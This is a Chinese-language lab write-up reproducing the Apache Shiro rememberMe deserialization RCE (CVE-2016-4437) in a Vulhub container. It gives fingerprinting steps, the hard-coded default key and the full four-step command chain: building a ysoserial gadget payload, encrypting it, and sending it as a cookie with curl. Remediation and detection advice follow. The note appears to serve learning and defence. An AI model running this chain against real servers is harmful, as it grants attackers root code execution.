# Apache Shiro rememberMe 反序列化（CVE-2016-4437，Shiro-550）

> D16（2026-12-23 ~ 12-24）复现笔记。状态：RCE 已打通（四步全由用户亲手执行），密钥对照实验闭环。
> 原始证据在 [raw/](raw/)，索引见 [raw/evidence.md](raw/evidence.md)。原理问答存档：[`notes/2026-12-23-shiro550-反序列化问答.md`](../../notes/2026-12-23-shiro550-反序列化问答.md)

## 1. 环境

| 项 | 值 |
|---|---|
| 靶场 | Vulhub `shiro/CVE-2016-4437`：Spring Boot 应用 `shirodemo-1.0-SNAPSHOT.jar` |
| 版本 | Apache Shiro **1.2.4**（漏洞区间 ≤ 1.2.4，硬编码密钥） |
| 容器 | `cve-2016-4437-web-1`，宿主端口 **8081**（[docker-compose.override.yml](docker-compose.override.yml) 把 8080 挪开，避开 dvwa 的 NAT 转发） |
| 登录口 | `admin:vulhub` |
| 执行身份 | 容器内 root |

```bash
cd D:\Dev\vulhub\shiro\CVE-2016-4437 && docker compose up -d
```

## 2. 指纹

- **rememberMe 处理链在启用**：带 `rememberMe=1` 访问 → 响应头 `Set-Cookie: rememberMe=deleteMe`（[raw/fingerprint.txt](raw/fingerprint.txt)）。原理：`CookieRememberMeManager` 收到 Cookie 走「Base64 解码 → AES 解密 → 反序列化」，任一步失败都回 `deleteMe` 清掉坏 Cookie
- **注意**：`deleteMe` 只证明「rememberMe 功能开启」，**不代表漏洞存在**——正常登录失败也会回它；反过来，利用成功时也可能出现它（gadget 执行完命令后，还原登录用户那步照样抛异常）。它是扫描器用来发现 Shiro 的信号，不是漏洞信号
- **漏洞前提**：密钥已知。≤ 1.2.4 硬编码 `kPH+bIxk5D2deZiIxcaaaA==`；更高版本若管理员手动配置了已知 key 同样可打
- 其他指纹：Shiro 特征包名（`org.apache.shiro` 报错栈）、默认登录页

## 3. 利用（四步，全链路）

工具：[yso.sh](yso.sh)（ysoserial 启动器）、[ShiroEncode.java](ShiroEncode.java)（AES-CBC 加密器，`javax.crypto` 实现，无外部依赖）。

```bash
# 1) 造 payload：CommonsBeanutils1 gadget，落到 TemplatesImpl 字节码执行命令
~/pt/D16/yso.sh CommonsBeanutils1 "touch /tmp/success16" > ~/pt/D16/payload.ser

# 2) 用默认密钥加密成 rememberMe Cookie（AES-CBC，随机 IV 前置，Base64）
java -cp ~/pt/D16 ShiroEncode ~/pt/D16/payload.ser "kPH+bIxk5D2deZiIxcaaaA==" | tee ~/pt/D16/rememberMe.txt

# 3) 发 Cookie（无回显，成败不看响应）
curl -sS -o /dev/null -w "http=%{http_code}\n" \
  -b "rememberMe=$(cat ~/pt/D16/rememberMe.txt)" http://192.168.56.1:8081/

# 4) 验证（宿主侧查容器）
docker exec cve-2016-4437-web-1 ls -la /tmp/success16
```

**链路分解**：

1. Shiro 用硬编码密钥解密 Cookie 成功 → `readObject()` 反序列化
2. `PriorityQueue.siftDown` 触发 `BeanComparator.compare()`（commons-beanutils 是 Shiro 自带依赖——gadget 选型匹配目标 classpath 的原因）
3. `compare()` 取 `TemplatesImpl.outputProperties` → 加载 `_bytecode` 字段里的类
4. 字节码静态块执行 `Runtime.exec("touch /tmp/success16")`

**两个关键点**：

- **Cookie 格式**：`rememberMe = Base64( IV(16字节) ‖ AES-CBC(密钥, 序列化对象) )`。Shiro 解密时取前 16 字节当 IV，其余是密文——加密端必须严格对称（[ShiroEncode.java](ShiroEncode.java) 的实现）
- **JDK 21 跑 ysoserial**：JPMS 锁了 `com.sun.org.apache.xalan.internal.*`（TemplatesImpl 内部类），要六个 `--add-opens` 解封，见 [yso.sh](yso.sh)；不加会 `IllegalAccessError`

## 4. 修复（对照实验直接验证）

**实验**（2026-12-24，同一 `payload17.ser` 只换密钥，[raw/wrongkey-headers.txt](raw/wrongkey-headers.txt)、[raw/key-oracle-verification.txt](raw/key-oracle-verification.txt)）：

| 密钥 | 响应 | 容器落地 |
|---|---|---|
| `kPH+bIxk5D2deZiIxcaaaA==`（默认） | `http=302` | **`/tmp/success17`**（05:23:37 UTC，root） |
| 16 个零字节（模拟已换 key） | `http=302` + `deleteMe` | **无任何落地** |

结论：**密钥是这条链唯一的闸门**。解密失败 → 反序列化根本不发生 → gadget 死在第一步。

修复路线：

1. **换 key**（任意版本可做）：`securityManager.rememberMeManager.cipherKey = <随机 128 位 Base64>`；密钥不再公开，伪造的 Cookie 解不开
2. **升级 ≥ 1.4.2**：SHIRO-650 之后 rememberMe 密钥**每次启动随机生成**，从根上消除「硬编码默认密钥」；1.2.5 ~ 1.4.1 仍可被默认密钥打，只是加了警告
3. 不需要 rememberMe 的应用直接禁用；WAF 侧可拦超长 rememberMe Cookie

残余风险：换 key 后仍有**密钥爆破**攻击面（工具用常见弱密钥字典逐个试，靠 DNS/HTTP 回调探针确认命中，不是靠响应头）——所以随机强 key 才算真修复。

## 5. 检测

- **访问日志**：rememberMe Cookie 异常巨大（Base64 数 KB，正常 rememberMe 只是一小段），或登录接口大量 400/302 + `deleteMe`
- **主机侧**：Java 进程（root）出现 `touch`、`curl`、反弹 shell 类子进程；`/tmp` 陌生文件
- **资产自查**：`unzip -p shiro-core-*.jar META-INF/MANIFEST.MF` 看版本；代码里 grep `kPH+bIxk5D2deZiIxcaaaA==` 或 `setCipherKey` 找硬编码/弱 key
- **勿当漏洞信号**：`deleteMe` 单独出现只是指纹；确认要靠回调探针或落地验证

## 复现时间线

| 时间（UTC） | 事件 |
|---|---|
| 12-23 02:26 | 指纹：`rememberMe=1` → `deleteMe`（[raw/fingerprint.txt](raw/fingerprint.txt)） |
| 12-23 02:58 | `yso.sh` 生成 CB1 payload（2777 字节，用户执行） |
| 12-23 03:02 | `ShiroEncode` 用默认密钥加密（用户执行） |
| 12-23 03:05 | 发 Cookie → **`/tmp/success16` 落地（root）**，RCE 打通 |
| 12-23 03:09 | B 块对照实验的两份 Cookie 生成；17:xx 用户要求关环境，实验中断 |
| 12-24 05:23 | 环境重启后重发：正确密钥 → `success17` 落地；错误密钥 → 无落地 + `deleteMe`。**对照闭环** |
